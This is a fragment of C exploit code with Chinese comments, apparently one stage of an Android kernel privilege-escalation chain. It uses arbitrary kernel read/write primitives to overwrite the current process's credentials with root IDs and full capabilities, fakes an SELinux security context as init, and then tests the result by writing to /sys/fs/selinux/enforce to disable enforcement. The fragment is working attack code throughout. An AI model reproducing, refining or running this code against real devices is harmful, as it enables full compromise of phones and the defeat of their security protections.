        /* ---------- 阶段 6 v9：pid=0 + cred 改 root 成功后，切 cred->security 到 SID=init(1570) 并测权限（退出码位图） ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0, taskp2 = 0;
          ssize_t o2 = noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          ssize_t o3 = noh_kread(hfd, (uintptr_t)eta, &taskp2, 8);
          if (!(o2 == 8 && taskp == taskp2 && taskp >= 0xffffffc000000000ULL)) return 27;
          uint64_t credp = 0;
          if (noh_kread(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &credp, 8) != 8 || credp < 0xffffffc000000000ULL) return 28;
          uint32_t zero = 0;
          if (noh_kwrite(hfd, (uintptr_t)(taskp + 0x7b0), &zero, 4) != 4) return 29;
          uint32_t ids[8];
          memset(ids, 0, sizeof(ids));
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x04), ids, 32) != 32) return 31;
          uint64_t z64 = 0, full = 0x7fffffffffULL;
          noh_kwrite(hfd, (uintptr_t)(credp + 0x28), &z64, 8);
          noh_kwrite(hfd, (uintptr_t)(credp + 0x30), &full, 8);
          noh_kwrite(hfd, (uintptr_t)(credp + 0x38), &full, 8);
          noh_kwrite(hfd, (uintptr_t)(credp + 0x40), &full, 8);
          noh_kwrite(hfd, (uintptr_t)(credp + 0x48), &z64, 8);
          if (getuid() != 0) return 40;
          /* 切 SID 到 init 1570 */
          uintptr_t fake_tsec = payload_base + 0x5000;
          uint32_t tsec[6];
          memset(tsec, 0, sizeof(tsec));
          tsec[0] = 1570; tsec[1] = 1570;
          if (noh_kwrite(hfd, fake_tsec, tsec, sizeof(tsec)) != (ssize_t)sizeof(tsec)) return 41;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x78), &fake_tsec, 8) != 8) return 42;
          int bits = 0;
          /* bit0: setresuid(0,0,0) 成功（说明 capability 检查通过） */
          errno = 0;
          long ru = syscall(SYS_setresuid, 0, 0, 0);
          if (ru == 0) bits |= 1;
          /* bit1/2: open/write /data/local/tmp/stage6_proof2.txt */
          int pf = open("/data/local/tmp/stage6_proof2.txt", O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC, 0644);
          if (pf >= 0) {
            bits |= 2;
            if (write(pf, "x", 1) == 1) bits |= 4;
            close(pf);
          }
          /* bit3/4: open/write /sys/fs/selinux/enforce */
          int efd = open("/sys/fs/selinux/enforce", O_WRONLY|O_CLOEXEC);
          if (efd >= 0) {
            bits |= 8;
            if (write(efd, "0\n", 2) == 2) bits |= 16;
            close(efd);
          }
          /* bit5: getuid==0 */
          if (getuid() == 0) bits |= 32;
          uid0 = 1;
          return 100 + bits;
        }
